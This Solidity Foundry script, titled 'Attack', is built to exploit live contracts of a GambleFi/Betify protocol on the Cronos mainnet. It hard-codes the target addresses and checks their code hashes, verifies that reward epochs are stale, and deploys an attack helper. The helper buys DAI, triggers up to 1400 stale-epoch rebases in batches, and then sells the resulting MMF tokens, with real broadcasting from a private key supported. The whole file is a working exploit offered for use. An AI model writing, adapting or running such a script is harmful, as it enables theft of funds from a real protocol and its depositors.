// SPDX-License-Identifier: MIT
pragma solidity 0.8.26;

import {Script} from "forge-std/Script.sol";
import {StdCheats} from "forge-std/StdCheats.sol";
import {GambleFiAttackHelper} from "../src/GambleFiAttackHelper.sol";

/// @title EX-126 guarded broadcast script (Cronos, chain id 25)
/// @dev Reads PRIVATE_KEY, BUY_DAI_WEI (default 20e18), LOOP_COUNT (default 1400), MMF_FRAC_BPS (default 4000),
///      SLIPPAGE_BPS (default 100), SIM_FUND (dry-run only) from env. Run WITHOUT --broadcast for dry-run.
///      Broadcast requires CONFIRM_BROADCAST=YES in run.sh and a private/own RPC URL.
interface IERC20V {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
}
interface IDistributorV {
    function nextEpochTime() external view returns (uint32);
    function epochLength() external view returns (uint32);
}
interface ITreasuryV {
    function isRewardManager(address) external view returns (bool);
}


contract Attack is Script, StdCheats {
    address constant BETIFY = 0xD465b6B4937D768075414D413e981Af0b49349Cc;
    address constant BETSLIP = 0x661AeCc6B62497cEad3d06eB4218743d55C5FA10;
    address constant STAKING = 0x335CAC92af7015BE7802170B62Ebc4C74900484d;
    address constant DISTRIBUTOR = 0x472B99F725A5000FF7d3CF22bc4F11c9Ec099E41;
    address constant TREASURY = 0x596a6DFf0CF36fABf75EDeB6aA2992C950Ff14bA;
    address constant DAI = 0xF2001B145b43032AAF5Ee2884e456CCd805F677D;
    address constant MMF = 0x97749c9B61F878a880DfE312d2594AE07AEd7656;
    address constant PAIR_DAI = 0x76F0ADfff61Fd9a542a36a98b96909Ec7D3a8C53;
    address constant PAIR_MMF = 0xe2c5275d86D2fB860F19a2CbBED9967d39AA73e8;

    bytes32 constant H_BETIFY = 0x4678795deaf48169c5b49011b590ad602eb2674a6cb7a640cd712a6781a9ddf5;
    bytes32 constant H_BETSLIP = 0xde9c48909dd89754fa9ee5d799dd5a7e9acc9689640c6b56d18d7205732c15f7;
    bytes32 constant H_STAKING = 0x73c45352dd57c3ccab73e3caa9e710f47ffefddafee4b904c72bc88f6dede9d7;
    bytes32 constant H_DISTRIBUTOR = 0xbcf327ca4f6d872c120821fe3cc4f9670aa61c4c1a61c09f910e2b81081d9ebc;
    bytes32 constant H_TREASURY = 0x03ca57c9c72c6b077e94c155882da44c476e7b04fdda8ba12f31bdfc4f0d1b0e;
    bytes32 constant H_PAIR = 0xfd700653f2d11e8d1caa7967dd00565b353d020c1e318ad65b8772e0421c8045;

    function run() external {
        require(block.chainid == 25, "WRONG_CHAIN_EXPECT_25");
        uint256 pk = vm.envUint("PRIVATE_KEY");
        address sender = vm.addr(pk);
        uint256 buyDai = vm.envOr("BUY_DAI_WEI", uint256(20e18));
        uint256 loopCount = vm.envOr("LOOP_COUNT", uint256(1400));
        uint256 mmfFracBps = vm.envOr("MMF_FRAC_BPS", uint256(4000));
        uint256 slippageBps = vm.envOr("SLIPPAGE_BPS", uint256(100));
        bool simFund = vm.envOr("SIM_FUND", false);

        require(BETIFY.codehash == H_BETIFY, "BETIFY_CODEHASH");
        require(BETSLIP.codehash == H_BETSLIP, "BETSLIP_CODEHASH");
        require(STAKING.codehash == H_STAKING, "STAKING_CODEHASH");
        require(DISTRIBUTOR.codehash == H_DISTRIBUTOR, "DISTRIBUTOR_CODEHASH");
        require(TREASURY.codehash == H_TREASURY, "TREASURY_CODEHASH");
        require(PAIR_DAI.codehash == H_PAIR && PAIR_MMF.codehash == H_PAIR, "PAIR_CODEHASH");

        require(ITreasuryV(TREASURY).isRewardManager(DISTRIBUTOR), "NOT_REWARD_MANAGER");
        uint32 nextEpoch = IDistributorV(DISTRIBUTOR).nextEpochTime();
        uint32 epochLen = IDistributorV(DISTRIBUTOR).epochLength();
        require(epochLen == 28800, "EPOCH_LENGTH");
        require(nextEpoch <= block.timestamp, "EPOCH_NOT_STALE");
        require((uint256(block.timestamp) - uint256(nextEpoch)) / uint256(epochLen) >= loopCount, "NOT_ENOUGH_STALE_EPOCHS");
        require(buyDai > 0 && loopCount >= 2 && loopCount <= 1400, "PARAMS");
        require(loopCount <= 1400, "LOOP_MAX_1400");
        require(IERC20V(DAI).balanceOf(PAIR_DAI) >= 4e18, "PAIR_DAI_LIQUIDITY");
        require(IERC20V(MMF).balanceOf(PAIR_MMF) >= 40000e18, "PAIR_MMF_LIQUIDITY");

        if (simFund) {
            // DRY-RUN ONLY: fund simulator sender with DAI/CRO so the full path can be simulated on a fork.
            deal(DAI, sender, buyDai + 1e18);
            vm.deal(sender, 200 ether);
        } else {
            require(IERC20V(DAI).balanceOf(sender) >= buyDai, "INSUFFICIENT_DAI");
        }

        vm.startBroadcast(pk);
        GambleFiAttackHelper helper = new GambleFiAttackHelper();
        require(IERC20V(DAI).approve(address(helper), buyDai), "APPROVE_HELPER");
        helper.stage1(buyDai, slippageBps);
        uint256 remaining = loopCount;
        uint256 perTx = 700;
        while (remaining > 0) {
            uint256 n = remaining > perTx ? perTx : remaining;
            helper.stage2(n);
            remaining -= n;
        }
        helper.stage3(mmfFracBps, slippageBps);
        vm.stopBroadcast();
    }
}
